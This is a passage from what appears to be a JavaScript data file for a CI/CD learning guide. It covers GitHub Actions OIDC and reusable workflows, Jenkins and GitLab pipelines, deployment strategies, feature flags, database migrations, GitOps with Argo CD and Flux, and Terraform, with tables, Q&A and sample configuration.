            ["Difference between secrets and variables?", "**Secrets** are encrypted, write-only in the UI and masked in logs: tokens, passwords. **Variables** are plain-text config you can read back: regions, URLs, flags. Both can be set at org, repo or environment level."],
            ["Why don't fork PRs get secrets?", "Anyone can open a fork PR and change the workflow or test code. If secrets were available, a malicious PR could print or send them. So GitHub gives fork PRs **no secrets** and a **read-only token**. Trusted steps that need secrets should run after merge or in a separate, carefully designed workflow."]
          ]
        },
        {
          id: "gha-oidc", t: "OIDC to cloud providers", level: "adv",
          tldr: "Workflows exchange a short-lived, signed GitHub identity token for temporary cloud credentials instead of storing keys.",
          points: [
            "Grant `permissions: id-token: write`. The job can then request a **JWT** from GitHub's OIDC provider (`https://token.actions.githubusercontent.com`).",
            "The token has claims such as `sub` (e.g. `repo:org/app:environment:production` or `repo:org/app:ref:refs/heads/main`), `aud`, `repository`, `ref`, `environment`, `job_workflow_ref`.",
            "In the cloud you register GitHub as an identity provider and write a **trust policy** that accepts only specific claims, e.g. this repo and the `production` environment.",
            "The cloud STS validates the signature and claims and returns **short-lived credentials** (AWS role session, Azure federated credential, GCP Workload Identity Federation).",
            "Benefits: no long-lived keys in secrets, nothing to rotate, fine-grained per branch/environment access, full audit trail in the cloud."
          ],
          code: {
            title: "AWS with OIDC",
            src: `permissions:
  id-token: write      # request the OIDC JWT
  contents: read

jobs:
  deploy:
    runs-on: ubuntu-latest
    environment: production
    steps:
      - uses: actions/checkout@v7
      - uses: aws-actions/configure-aws-credentials@v6
        with:
          role-to-assume: arn:aws:iam::123456789012:role/gha-deploy-prod
          aws-region: eu-west-1
      - run: aws sts get-caller-identity
      - run: aws s3 sync ./dist s3://my-app-prod --delete`
          },
          tips: [
            "The biggest OIDC mistake is a loose trust policy like `repo:org/*`, which lets any repo or branch assume a production role. Match the exact `sub`.",
            "Bind production roles to the **environment** claim so only jobs that passed the environment's approval can get credentials."
          ],
          qa: [
            ["How do you deploy to AWS from GitHub Actions without storing access keys?", "Use **OIDC**. Create an IAM OIDC identity provider for `token.actions.githubusercontent.com` and a role whose trust policy checks `aud` = `sts.amazonaws.com` and a specific `sub` such as `repo:org/app:environment:production`. In the workflow grant `id-token: write` and use `aws-actions/configure-aws-credentials` with `role-to-assume`. The job gets temporary credentials that expire quickly."],
            ["Why is OIDC better than storing a cloud key as a secret?", "A stored key is **long-lived**, has to be rotated, and works from anywhere if leaked. OIDC credentials are **short-lived**, issued only to a workflow whose claims match the trust policy, and nothing secret is stored in GitHub."],
            ["What claims would you restrict on, and why?", "At minimum the `sub` claim, which includes the repo and either the branch, tag, environment or PR. For production, restrict to `environment:production` so approvals are enforced. For shared reusable deploy workflows, check `job_workflow_ref` so only the approved workflow can assume the role."]
          ],
          hood: {
            impl: "OIDC is a token exchange: GitHub signs who the job is, the cloud verifies it and returns temporary credentials.",
            diagram: `┌──────────────┐ 1 request JWT (id-token: write) ┌──────────────────┐
│ Job on       │────────────────────────────────►│ GitHub OIDC      │
│ runner       │◄────────────────────────────────│ provider         │
└──────┬───────┘ 2 signed JWT: sub, aud, ref ... └──────────────────┘
       │ 3 AssumeRoleWithWebIdentity(JWT)
       ▼
┌──────────────────────────────┐  4 fetch GitHub JWKS, verify
│ Cloud STS / IAM              │     signature + issuer + aud
│ trust policy:                │  5 check sub == repo:org/app:
│   sub = repo:org/app:env:prod│        environment:production
└──────┬───────────────────────┘
       │ 6 temporary credentials (e.g. 1 hour)
       ▼
┌──────────────┐
│ aws / az /   │ deploy with short-lived creds
│ gcloud CLI   │
└──────────────┘`,
            points: [
              "Nothing long-lived crosses the boundary; the JWT is valid for minutes and only for the audience it names.",
              "Security comes from the **trust policy conditions**. The cloud, not GitHub, decides who gets in."
            ]
          }
        },
        {
          id: "gha-reuse", t: "Reusable workflows vs composite actions", level: "mid",
          tldr: "Reuse whole jobs with a reusable workflow; reuse a sequence of steps with a composite action.",
          points: [
            "**Reusable workflow**: a workflow with `on: workflow_call`, defining `inputs`, `secrets` and `outputs`. Called at **job level**: `jobs.x.uses: org/repo/.github/workflows/deploy.yml@v1`.",
            "It can contain many jobs, choose its own runners, and use environments. You can nest up to **10 levels** and call up to **50** unique reusable workflows from one workflow file.",
            "Caller `env` is not passed in. Secrets must be passed explicitly or with `secrets: inherit`.",
            "**Composite action**: `action.yml` with `runs.using: composite` and a list of steps. Called as a **step**: `uses: ./.github/actions/setup`. Each `run` step must declare `shell`.",
            "Composite actions run inside the caller's job and runner; they cannot pick a runner or define jobs. They cannot read secrets directly, so pass them as inputs.",
            "Rule of thumb: standardise a **pipeline** (build → scan → deploy with approvals) as a reusable workflow; standardise **setup steps** (install toolchain + cache) as a composite action."
          ],
          table: {
            title: "Reusable workflow vs composite action",
            head: ["", "Reusable workflow", "Composite action"],
            rows: [
              ["Reuses", "Jobs", "Steps"],
              ["Called from", "`jobs.<id>.uses`", "`steps[*].uses`"],
              ["Own runner / multiple jobs", "Yes", "No, runs in caller's job"],
              ["Environments & approvals", "Yes", "No"],
              ["Secrets", "`secrets:` or `inherit`", "Only as inputs"],
              ["Logs", "Separate job logs", "Shown inside one step"],
              ["Typical use", "Org-wide deploy pipeline", "Setup toolchain + cache"]
            ]
          },
          code: [
            {
              title: "Reusable workflow (.github/workflows/deploy.yml)",
              src: `on:
  workflow_call:
    inputs:
      environment:
        type: string
        required: true
      image:
        type: string
        required: true
    secrets:
      SLACK_WEBHOOK:
        required: false
    outputs:
      url:
        value: \${{ jobs.deploy.outputs.url }}

jobs:
  deploy:
    runs-on: ubuntu-latest
    environment: \${{ inputs.environment }}
    permissions:
      id-token: write
      contents: read
    outputs:
      url: \${{ steps.d.outputs.url }}
    steps:
      - id: d
        run: |
          echo "deploying \${{ inputs.image }}"
          echo "url=https://\${{ inputs.environment }}.example.com" >> "$GITHUB_OUTPUT"`
            },
            {
              title: "Caller and composite action",
              src: `# caller: .github/workflows/release.yml
jobs:
  staging:
    uses: my-org/platform/.github/workflows/deploy.yml@v1
    with:
      environment: staging
      image: ghcr.io/my-org/app:sha-\${{ github.sha }}
    secrets: inherit

# composite: .github/actions/setup/action.yml
name: Setup app
description: Install Node and dependencies
inputs:
  node-version:
    default: "24"
runs:
  using: composite
  steps:
    - uses: actions/setup-node@v7
      with:
        node-version: \${{ inputs.node-version }}
        cache: npm
    - run: npm ci
      shell: bash`
            }
          ],
          tips: [
            "Version shared workflows and actions with tags (`@v1`) or SHAs, and treat changes like a public API.",
            "Permissions in a called workflow can only stay the same or be **reduced** compared with the caller's job, never elevated."
          ],
          qa: [
            ["Reusable workflow vs composite action: when do you use each?", "A **reusable workflow** reuses **jobs**: it picks runners, can have several jobs, uses environments and approvals, and gets secrets. Use it to standardise a whole pipeline across repos. A **composite action** bundles **steps** that run inside the caller's job, like installing a toolchain with caching. It is lighter but cannot choose a runner or use environments."],
            ["How do secrets reach a reusable workflow?", "They are **not** passed automatically. The caller either lists them under `secrets:` or uses `secrets: inherit` to pass all its secrets. The called workflow declares which secrets it expects under `on.workflow_call.secrets`. Environment secrets apply if the called job sets `environment`."],
            ["How would you roll out a standard pipeline to 200 repos?", "Put the build, scan and deploy logic in a **reusable workflow** in a central repo, versioned with tags. Each service has a tiny caller workflow. Use org **rulesets / required workflows** to enforce it, Dependabot to bump the version, and OIDC trust policies that check `job_workflow_ref` so only the central deploy workflow can deploy."]
          ]
        }
      ]
    },
    {
      g: "Jenkins, GitLab & other tools",
      items: [
        {
          id: "jenkins", t: "Jenkins: pipeline as code", level: "mid",
          tldr: "Jenkins runs a `Jenkinsfile` from the repo on agents; declarative syntax is the default choice.",
          points: [
            "Jenkins is a self-hosted, open-source automation server. Pipelines are defined in a **Jenkinsfile** (Groovy DSL) committed with the code.",
            "**Declarative** pipeline: `pipeline { agent … stages { stage { steps { } } } post { } }`. Structured, validated, easier to read; supports `when`, `options`, `environment`, `parallel`, `input`.",
            "**Scripted** pipeline: `node { stage('x') { … } }`. Plain Groovy, very flexible, but harder to maintain. Use `script { }` blocks inside declarative for small bits of logic.",
            "**Controller** schedules and stores config; **agents** run builds (static nodes, Docker, Kubernetes pods). Do not run builds on the controller.",
            "Features come from **plugins** (Git, Pipeline, Credentials, Docker, Kubernetes, Blue Ocean …). Plugins are powerful but are the main source of upgrade pain and CVEs.",
            "**Multibranch pipelines** build every branch and PR automatically. **Shared libraries** (`@Library`) reuse pipeline code across repos. Credentials via `withCredentials` or `credentials()`."
          ],
          table: {
            title: "Declarative vs scripted",
            head: ["", "Declarative", "Scripted"],
            rows: [
              ["Root block", "`pipeline { }`", "`node { }`"],
              ["Syntax", "Fixed structure, validated before run", "Any Groovy"],
              ["Learning curve", "Low", "Higher"],
              ["Conditions", "`when { branch 'main' }`", "`if (...) { }`"],
              ["Post actions", "`post { always / failure }`", "`try / catch / finally`"],
              ["Use when", "Almost always", "Complex dynamic logic (or move it into a shared library)"]
            ]
          },
          code: [
            {
              title: "Declarative Jenkinsfile",
              lang: "text",
              src: `pipeline {
    agent { docker { image 'node:24' } }
    options {
        timeout(time: 30, unit: 'MINUTES')
        disableConcurrentBuilds()
    }
    environment {
        CI = 'true'
    }
    stages {
        stage('Install') { steps { sh 'npm ci' } }
        stage('Checks') {
            parallel {
                stage('Lint') { steps { sh 'npm run lint' } }
                stage('Test') { steps { sh 'npm test' } }
            }
        }
        stage('Deploy') {
            when { branch 'main' }
            steps {
                input message: 'Deploy to production?'
                withCredentials([string(credentialsId: 'deploy-token', variable: 'TOKEN')]) {
                    sh './deploy.sh'
                }
            }
        }
    }
    post {
        always  { junit 'reports/**/*.xml' }
        failure { echo 'Build failed' }
    }
}`
            },
            {
              title: "Same idea, scripted",
              lang: "text",
              src: `node('linux') {
    stage('Checkout') { checkout scm }
    stage('Test') {
        try {
            sh 'npm ci && npm test'
        } finally {
            junit 'reports/**/*.xml'
        }
    }
    if (env.BRANCH_NAME == 'main') {
        stage('Deploy') { sh './deploy.sh' }
    }
}`
            }
          ],
          tips: [
            "Use `sh './deploy.sh'` with credentials in environment variables, not Groovy string interpolation of secrets (`\"${TOKEN}\"` in double quotes), which can leak them.",
            "An `input` step inside a stage that holds an agent blocks that executor; put approvals in a stage with `agent none` or before allocating an agent."
          ],
          qa: [
            ["Declarative vs scripted Jenkins pipeline?", "**Declarative** uses a fixed structure (`pipeline`, `agent`, `stages`, `steps`, `post`) that Jenkins validates before running; it is easier to read and the default choice. **Scripted** is plain Groovy inside `node { }`, more flexible but harder to maintain. You can mix them with `script { }` blocks, and complex logic should go into a shared library."],
            ["What are Jenkins agents and why not build on the controller?", "**Agents** are machines or containers that execute pipeline steps; the **controller** schedules work, stores configuration and serves the UI. Builds on the controller can read its files and secrets and compete for its resources, so security and stability require running builds on agents, often ephemeral Kubernetes pods."],
            ["What are the main pain points of Jenkins compared with hosted CI?", "You **operate it yourself**: upgrades, plugin compatibility, security patches, backups and agent scaling. Plugin sprawl causes CVEs and breakage. In return you get full control, on-prem hosting and a huge plugin ecosystem."]
          ]
        },
        {
          id: "gitlab-compare", t: "GitLab CI & tool comparison", level: "basic",
          tldr: "GitLab CI uses one `.gitlab-ci.yml` with stages and jobs; most CI tools share the same concepts with different names.",
          points: [
            "GitLab CI config lives in `.gitlab-ci.yml`. **Stages** run in order; jobs in the same stage run in parallel. `needs:` builds a DAG to skip waiting for a whole stage.",
            "Jobs run on **GitLab Runners** (shared SaaS runners or self-managed; executors like Docker, shell, Kubernetes).",
            "Key keywords: `image`, `script`, `rules` (conditions; preferred over old `only/except`), `artifacts`, `cache`, `environment`, `when: manual`, `include` (reuse templates), `extends`.",
            "Variables and protected/masked CI/CD variables hold secrets; `id_tokens` supports OIDC to clouds.",
            "Other tools: CircleCI, Azure Pipelines, Bitbucket Pipelines, Buildkite (hosted control plane + your agents), Tekton (Kubernetes-native), AWS CodePipeline."
          ],
          table: {
            title: "GitHub Actions vs GitLab CI vs Jenkins",
            head: ["", "GitHub Actions", "GitLab CI", "Jenkins"],
            rows: [
              ["Config", "`.github/workflows/*.yml`", "`.gitlab-ci.yml`", "`Jenkinsfile` (Groovy)"],
              ["Hosting", "SaaS (+ self-hosted runners), GHES", "SaaS or self-managed", "Self-hosted only"],
              ["Unit of work", "Workflow → jobs → steps", "Pipeline → stages → jobs", "Pipeline → stages → steps"],
              ["Ordering", "Parallel jobs + `needs`", "Stages in order + `needs` DAG", "Sequential stages + `parallel`"],
              ["Reuse", "Actions, reusable workflows", "`include`, `extends`, CI/CD components", "Shared libraries, plugins"],
              ["Executors", "Hosted VMs / self-hosted runners", "GitLab Runners", "Agents"],
              ["Ecosystem", "Marketplace actions", "Built-in DevSecOps features", "1,000+ plugins"],
              ["Ops burden", "Low", "Low (SaaS) to medium", "High"]
            ]
          },
          code: {
            title: ".gitlab-ci.yml",
            src: `stages: [test, build, deploy]

default:
  image: node:24

test:
  stage: test
  cache:
    key:
      files: [package-lock.json]
    paths: [.npm/]
  script:
    - npm ci --cache .npm
    - npm test

build:
  stage: build
  script: npm run build
  artifacts:
    paths: [dist/]
    expire_in: 1 week

deploy_prod:
  stage: deploy
  environment: production
  script: ./deploy.sh dist/
  rules:
    - if: $CI_COMMIT_BRANCH == $CI_DEFAULT_BRANCH
      when: manual`
          },
          tips: [
            "Concept names change between tools but the ideas are the same: trigger, job graph, executor, cache, artifact, secret, environment, approval.",
            "Pick a CI tool close to where the code lives unless there is a strong reason (on-prem, existing investment) to run your own."
          ],
          qa: [
            ["How does a GitLab pipeline differ from a GitHub Actions workflow?", "GitLab orders jobs by **stages**: all jobs in a stage run in parallel and the next stage starts when the previous one succeeds, with `needs` for a DAG. GitHub Actions has no stages: **jobs are parallel by default** and you order them only with `needs`. GitLab uses `rules` and `when: manual`; GitHub uses `if` and environment approvals."],
            ["How would you choose between Jenkins, GitHub Actions and GitLab CI?", "If code is on GitHub, **GitHub Actions** is usually simplest: no servers, tight PR integration, OIDC, marketplace. If the org uses GitLab, its built-in CI and security features win. **Jenkins** fits when you need full on-prem control, have heavy existing investment, or unusual integrations, and you accept the operational cost."]
          ]
        }
      ]
    },
    {
      g: "Releasing safely",
      items: [
        {
          id: "deploy-strategies", t: "Deployment strategies", level: "mid",
          tldr: "Choose how traffic moves from old to new: all at once, gradually, by switch, by percentage, by segment or as a mirror.",
          points: [
            "**Recreate**: stop old, start new. Simple, but downtime. OK for dev or apps that cannot run two versions at once.",
            "**Rolling**: replace instances in batches (Kubernetes default: `maxSurge`, `maxUnavailable`). No extra cluster, but old and new run together and rollback is another rollout.",
            "**Blue-green**: run the new version (green) next to the old (blue), test it, then switch the router/load balancer. Instant rollback by switching back; needs double capacity.",
            "**Canary**: send a small share (1% → 10% → 50% → 100%) to the new version, compare error rate and latency, and auto-abort on regressions (Argo Rollouts, Flagger, cloud deploy tools).",
            "**A/B testing**: route specific users or segments to variants to measure a **business** metric. It is an experiment, not just a safety technique.",
            "**Shadow (dark launch / mirroring)**: copy real traffic to the new version and discard its responses. Tests load and correctness with zero user impact; beware side effects like double writes or emails."
          ],
          table: {
            title: "Deployment strategies compared",
            head: ["Strategy", "Downtime", "Rollback speed", "Extra cost", "Users exposed to bugs", "Best for"],
            rows: [
              ["Recreate", "Yes", "Slow (redeploy)", "None", "All", "Dev, batch jobs, incompatible versions"],
              ["Rolling", "No", "Medium (roll back)", "Small surge", "Growing share", "Default for stateless services"],
              ["Blue-green", "No", "Instant (switch)", "2× during release", "All after switch", "Critical apps needing fast rollback"],
              ["Canary", "No", "Fast (shift traffic)", "Small", "Small %", "High-traffic services with good metrics"],
              ["A/B", "No", "Fast", "Small", "Chosen segment", "Product experiments"],
              ["Shadow", "No", "N/A (not live)", "Up to 2× load", "None", "Risky rewrites, performance validation"]
            ]
          },
          code: {
            title: "Kubernetes rolling update settings",
            src: `apiVersion: apps/v1
kind: Deployment
metadata:
  name: api
spec:
  replicas: 6
  strategy:
    type: RollingUpdate            # or Recreate
    rollingUpdate:
      maxSurge: 25%                # extra pods allowed during rollout
      maxUnavailable: 0            # never drop below desired capacity
  selector:
    matchLabels: { app: api }
  template:
    metadata:
      labels: { app: api }
    spec:
      containers:
        - name: api
          image: ghcr.io/my-org/api@sha256:4f1c...   # deploy by digest
          readinessProbe:
            httpGet: { path: /healthz, port: 8080 }`
          },
          tips: [
            "Rolling and canary both run **two versions at once**, so APIs, events and DB schemas must be backward compatible.",
            "Without a **readiness probe**, Kubernetes sends traffic to pods that are not ready, and a rolling update can cause errors."
          ],
          qa: [
            ["Blue-green vs canary deployment?", "**Blue-green** keeps two full environments and switches **all** traffic at once after testing green; rollback is an instant switch back, but you pay for double capacity. **Canary** shifts a **small percentage** of real traffic first and grows it while watching metrics, so a bad release hits few users; it needs good observability and traffic-splitting."],
            ["Canary vs A/B testing?", "A **canary** is a **safety** technique: same features, new version, random small share, judged on technical metrics like errors and latency. **A/B testing** is a **product experiment**: different variants for chosen user segments, judged on business metrics like conversion. The tooling can overlap."],
            ["What is a shadow deployment and what is the risk?", "The new version receives a **copy of live traffic**, but its responses are thrown away. It is great for checking performance and output diffs before a risky rewrite. The risk is **side effects**: the shadow must not charge cards, send emails or write to the real database, so stub or isolate those."],
            ["How would you automate canary analysis?", "Use a controller such as **Argo Rollouts** or Flagger with a service mesh or ingress that can split traffic. Define steps (5%, 25%, 50%, 100%) with pauses and an **analysis** that queries metrics (e.g. Prometheus error rate and p99 latency) against thresholds. If a check fails, the controller aborts and moves traffic back automatically."]
          ],
          hood: {
            impl: "Blue-green and canary both depend on a traffic layer (load balancer, ingress, mesh) that can change where requests go without redeploying.",
            diagram: `Blue-green                         Canary
            users                              users
              │                                  │
       ┌──────▼──────┐                   ┌───────▼───────┐
       │   router    │                   │ router / mesh │
       └──────┬──────┘                   └──┬─────────┬──┘
   100% (flip)│                         95% │         │ 5%
      ┌───────┴────────┐                    ▼         ▼
      ▼                ▼               ┌────────┐ ┌────────┐
┌──────────┐    ┌──────────┐           │ v1 × 9 │ │ v2 × 1 │
│ blue v1  │    │ green v2 │           └────────┘ └───┬────┘
│ (idle)   │    │ (live)   │                          │ metrics
└──────────┘    └──────────┘              analysis: errors, p99
rollback = flip back to blue      pass → 25% → 50% → 100%
                                  fail → 0% (auto rollback)`,
            points: [
              "Blue-green moves **all** traffic at a single moment; canary moves it in steps guarded by metrics.",
              "Sticky sessions and long-lived connections (WebSockets) slow down how fast traffic actually drains from the old version."
            ]
          }
        },
        {
          id: "flags-trunk", t: "Feature flags & trunk-based development", level: "mid",
          tldr: "Merge small changes to main daily and hide unfinished work behind flags, so deploy and release become separate decisions.",
          points: [
            "**Trunk-based development**: everyone commits to one main branch (trunk) directly or through **short-lived** branches (hours to a day or two). It is the branching model that enables real CI.",
            "Compared with **GitFlow** (long-lived `develop`, `release`, `hotfix` branches), trunk-based avoids big merges and integration hell; GitFlow fits versioned, multi-release products better.",
            "**Feature flags** (toggles) wrap new code paths in a runtime condition. Code is **deployed dark** and **released** later by turning the flag on, for some users or a percentage.",
            "Flag types: **release** (temporary, hide unfinished work), **experiment** (A/B), **ops / kill switch** (turn off a costly feature under load), **permission** (premium users).",
            "Tools: LaunchDarkly, Unleash, Flagsmith, cloud feature managers; **OpenFeature** is a vendor-neutral CNCF API.",
            "Costs: flag debt and combinatorial testing. Give each flag an owner and an expiry, and remove it once fully released."
          ],
          table: {
            title: "Branching models",
            head: ["", "Trunk-based", "GitHub flow", "GitFlow"],
            rows: [
              ["Long-lived branches", "Only main", "Only main", "main + develop (+ release/hotfix)"],
              ["Feature branch life", "Hours–1 day", "Days", "Days–weeks"],
              ["Unfinished work", "Feature flags", "Branch until done", "Branch until release"],
              ["Fits", "CI/CD, SaaS", "Small teams, web apps", "Versioned/boxed releases"]
            ]
          },
          code: {
            title: "Flag-gated code path (illustrative)",
            lang: "js",
            src: `const flags = { newCheckout: { enabled: true, percent: 20 } };

function bucket(userId) {            // stable 0-99 bucket per user
  let h = 0;
  for (const c of userId) h = (h * 31 + c.charCodeAt(0)) % 1000;
  return h % 100;
}

function isOn(name, userId) {
  const f = flags[name];
  return Boolean(f && f.enabled && bucket(userId) < f.percent);
}

for (const u of ['alice', 'bob', 'carol', 'dave']) {
  console.log(u, bucket(u), isOn('newCheckout', u) ? 'new' : 'old');
}`,
            out: `alice 40 old
bob 17 new
carol 9 new
dave 76 old`
          },
          tips: [
            "Hash on a stable id (user or account) so a user does not flip between variants on every request.",
            "Flags are not a substitute for backward-compatible schemas; old and new code paths still share the same database."
          ],
          qa: [
            ["What is trunk-based development and why does it matter for CI/CD?", "Everyone integrates into **one main branch** at least daily, using tiny short-lived branches or direct commits. It keeps changes small and conflicts rare, so main is always close to releasable. Long-lived branches delay integration, which is the opposite of CI."],
            ["How do feature flags separate deploy from release?", "The new code is **deployed** to production but switched off. **Releasing** is then a runtime change: turn the flag on for staff, then 5% of users, then everyone, without a new deploy. If something breaks, turning the flag off is faster than any rollback."],
            ["What are the downsides of feature flags?", "**Flag debt**: stale flags clutter code and create untested combinations. Mitigate with owners, expiry dates, lint rules or dashboards for old flags, and removing the flag soon after full rollout. Flag evaluation also adds a dependency, so SDKs should cache and fail safe to a default."]
          ]
        },
        {
          id: "rollbacks-migrations", t: "Rollbacks, roll-forward & database migrations", level: "adv",
          tldr: "Keep the previous artifact ready to redeploy, prefer small fixes forward when safe, and make every schema change backward compatible.",
          points: [
            "**Rollback**: redeploy the last known-good artifact (old image digest, `kubectl rollout undo`, flip blue-green, Argo CD sync to previous commit). Fast when the artifact is immutable and still stored.",
            "**Roll-forward**: ship a new fix through the normal pipeline. Better when rollback is impossible (data already migrated) or the fix is tiny; needs a fast pipeline.",
            "Code rolls back easily; **data does not**. Destructive migrations (drop/rename column) make rollback unsafe.",
            "Use **expand → migrate → contract** (parallel change): add new schema (nullable column/new table), deploy code that writes both and reads new, backfill, then later remove the old column in a separate release.",
            "Run migrations as a **separate pipeline step or job** before the new code rolls out, using versioned tools (Flyway, Liquibase, Alembic, Prisma, EF Core). Only one runner should migrate at a time (locking).",
            "Make migrations **online**: avoid long table locks (e.g. create indexes concurrently in Postgres, batch backfills)."
          ],
          table: {
            title: "Renaming a column safely (expand / contract)",
            head: ["Release", "Schema", "App code", "Rollback safe?"],
            rows: [
              ["1 Expand", "Add `full_name` (nullable)", "Writes `name` and `full_name`, reads `name`", "Yes"],
              ["2 Migrate", "Backfill `full_name` in batches", "Reads `full_name`, still writes both", "Yes"],
              ["3 Switch", "Make `full_name` NOT NULL", "Only uses `full_name`", "Yes (old column still there)"],
              ["4 Contract", "Drop `name`", "No change", "Only to release 3"]
            ]
          },
          code: {
            title: "Migrate, deploy, verify, auto-rollback",
            src: `on:
  workflow_dispatch:
    inputs:
      digest:
        description: "Image digest to release (sha256:...)"
        required: true

jobs:
  migrate:
    runs-on: ubuntu-latest
    environment: production
    concurrency: { group: db-migrate-prod, cancel-in-progress: false }
    steps:
      - uses: actions/checkout@v7
      - uses: actions/setup-node@v7
        with: { node-version: 24, cache: npm }
      - run: npm ci
      - run: npx prisma migrate deploy       # applies pending migrations only
        env:
          DATABASE_URL: \${{ secrets.DATABASE_URL }}

  deploy:
    needs: migrate
    runs-on: ubuntu-latest
    environment: production
    steps:
      # cluster credentials (e.g. via OIDC) omitted for brevity
      - run: kubectl set image deploy/api api=\${{ vars.IMAGE }}@\${{ inputs.digest }}
      - run: kubectl rollout status deploy/api --timeout=5m
      - name: Smoke test
        run: curl --fail --retry 5 --retry-delay 5 https://api.example.com/healthz
      - name: Roll back on failure
        if: failure()
        run: kubectl rollout undo deploy/api`
          },
          tips: [
            "Never ship a destructive migration in the same release as the code that stops using the column.",
            "Test rollbacks regularly. A rollback path that was never exercised often fails when you need it."
          ],
          qa: [
            ["Rollback vs roll-forward: when do you choose each?", "**Rollback** (redeploy the previous artifact) is the default when a release is clearly bad and the change is reversible: it is fast and well tested. **Roll-forward** fits when the fix is small and the pipeline is fast, or when rollback is unsafe because data or schema already changed. Mature teams can do both and decide by time to recovery."],
            ["How do you handle database migrations in a CI/CD pipeline with zero downtime?", "Use versioned migration files applied by a tool in a **dedicated pipeline step** before rollout, with a lock so only one runs. Every migration must be **backward compatible** with the currently running code, because old and new versions overlap during rolling or canary deploys. Breaking changes are split with **expand → migrate → contract** across several releases."],
            ["Your deploy included a migration that dropped a column and now you must roll back. What now?", "The old code expects the column, so a plain code rollback fails. Options: restore the column (from backup or point-in-time recovery for the data) or **roll forward** a fix. The lesson is to never drop in the same release: contract only after the code that stopped using the column has been stable for a while."],
            ["What makes a rollback fast and reliable?", "**Immutable, retained artifacts** (old image digests still in the registry), deploy by digest, automated rollback command or traffic switch, backward-compatible schemas, health checks that trigger it automatically, and practising it regularly."]
          ]
        }
      ]
    },
    {
      g: "GitOps & infrastructure",
      items: [
        {
          id: "gitops", t: "GitOps with Argo CD & Flux", level: "adv",
          tldr: "Git is the single source of truth for desired state; an agent in the cluster pulls it and keeps reality in sync.",
          points: [
            "GitOps principles (OpenGitOps): desired state is **declarative**, **versioned and immutable** in Git, **pulled automatically** by agents, and **continuously reconciled**.",
            "**Push model** (classic CD): the CI job runs `kubectl apply` with cluster credentials. **Pull model** (GitOps): an in-cluster controller watches Git and applies changes; CI never touches the cluster.",
            "**Argo CD**: `Application` CRD points to a repo path (plain YAML, Helm, Kustomize) and a destination cluster. Web UI, sync status, health, `selfHeal` and `prune`, ApplicationSets for many apps or clusters.",
            "**Flux**: a set of controllers (`GitRepository`/`OCIRepository` sources, `Kustomization`, `HelmRelease`), CLI-first, with image automation controllers that can commit new tags to Git.",
            "Typical flow: CI builds and pushes the image, then opens a PR or commit that bumps the image tag/digest in a **config repo**. Argo CD or Flux deploys it. Rollback = `git revert`.",
            "Drift: manual `kubectl edit` is detected; with self-heal it is reverted to Git's state."
          ],
          table: {
            title: "Argo CD vs Flux",
            head: ["", "Argo CD", "Flux"],
            rows: [
              ["Interface", "Rich web UI + CLI", "CLI + CRDs (UIs are add-ons)"],
              ["Core object", "`Application` / `ApplicationSet`", "`Kustomization`, `HelmRelease` + sources"],
              ["Multi-cluster", "One Argo CD can manage many clusters", "Usually Flux per cluster"],
              ["Image update automation", "Argo CD Image Updater (separate)", "Built-in image automation controllers"],
              ["Progressive delivery", "Argo Rollouts", "Flagger"],
              ["Both", "CNCF graduated, pull-based, Helm & Kustomize", "CNCF graduated, pull-based, Helm & Kustomize"]
            ]
          },
          code: {
            title: "Argo CD Application",
            src: `apiVersion: argoproj.io/v1alpha1
kind: Application
metadata:
  name: api-prod
  namespace: argocd
spec:
  project: default
  source:
    repoURL: https://github.com/my-org/deploy-config.git
    targetRevision: main
    path: apps/api/overlays/prod      # Kustomize overlay
  destination:
    server: https://kubernetes.default.svc
    namespace: api
  syncPolicy:
    automated:
      prune: true                     # delete resources removed from Git
      selfHeal: true                  # revert manual drift
    syncOptions:
      - CreateNamespace=true`
          },
          tips: [
            "Keep app source and deployment config in **separate repos** (or separate paths with separate permissions) so a CI commit that bumps a tag does not retrigger the app build.",
            "Secrets do not go into Git in plain text; use Sealed Secrets, SOPS, or External Secrets Operator with a cloud secret store."
          ],
          qa: [
            ["What is GitOps and how is it different from a normal CD pipeline?", "In GitOps, **Git holds the desired state** of the system, and an agent inside the cluster (Argo CD, Flux) **pulls** and continuously reconciles it. A normal pipeline **pushes** changes with `kubectl` or Helm from CI. GitOps removes cluster credentials from CI, gives an audit trail via Git history, detects drift, and makes rollback a `git revert`."],
            ["How does a new image get deployed in a GitOps setup?", "CI builds, tests and pushes the image, then updates the image tag or digest in the **config repo** (a commit or a PR, often by a bot or Flux image automation / Argo CD Image Updater). The GitOps controller sees the new commit, syncs the cluster, and reports health back."],
            ["What happens if someone changes a resource manually with kubectl?", "The controller detects **drift** because live state differs from Git. With **self-heal** on, it reverts the change; otherwise the app shows OutOfSync. The right fix is to change Git, so every change is reviewed and recorded."]
          ],
          hood: {
            impl: "A GitOps controller runs a reconcile loop: fetch desired state, render it, diff against live objects, apply the difference.",
            diagram: `┌────────────┐ push image  ┌──────────────┐
│  CI build  │────────────►│   Registry   │
└─────┬──────┘             └──────▲───────┘
      │ commit new digest         │ pull image
      ▼                           │
┌────────────┐  poll / webhook ┌──┴───────────────────────────┐
│ Config repo│◄────────────────│ Cluster                      │
│ (Git)      │                 │ ┌──────────────────────────┐ │
└────────────┘                 │ │ Argo CD / Flux controller│ │
                               │ │ loop:                    │ │
                               │ │  1 fetch + render        │ │
                               │ │  2 diff with live state  │ │
                               │ │  3 apply / prune         │ │
                               │ │  4 report health         │ │
                               │ └──────────────────────────┘ │
                               └──────────────────────────────┘`,
            points: [
              "CI never holds cluster credentials; only the in-cluster controller can change the cluster.",
              "The loop runs on a timer as well as on webhooks, so drift is corrected even when Git does not change."
            ]
          }
        },
        {
          id: "terraform-pipelines", t: "Infrastructure as code in pipelines (Terraform)", level: "adv",
          tldr: "Run `plan` on every PR for review, and `apply` exactly the reviewed plan on merge, with locked remote state and OIDC credentials.",
          points: [
            "**IaC** (Terraform/OpenTofu, Pulumi, CloudFormation, Bicep) puts infrastructure in versioned, reviewed code, so the same pipeline ideas apply.",
            "On PR: `fmt -check`, `validate`, lint/scan (tflint, Checkov, Trivy), then `terraform plan` and post the plan as a PR comment.",
            "On merge (or after approval): `terraform apply` of the **saved plan file**, so what runs is exactly what was reviewed. Apply fails if state changed since the plan.",
            "Use **remote state** with **locking** (S3 with lockfile or DynamoDB, Terraform Cloud, GCS, Azure Blob) so two pipelines cannot write at once. Add `concurrency` per workspace too.",
            "Separate state per environment/component to limit blast radius. Use OIDC for cloud credentials; give plan jobs read-only roles and apply jobs write roles.",
            "Schedule a nightly `plan -detailed-exitcode` to detect **drift** (exit code 2 means changes present)."
          ],
          code: {
            title: "Terraform plan on PR, apply on main",
            src: `on:
  pull_request:
    paths: ["infra/**"]
  push:
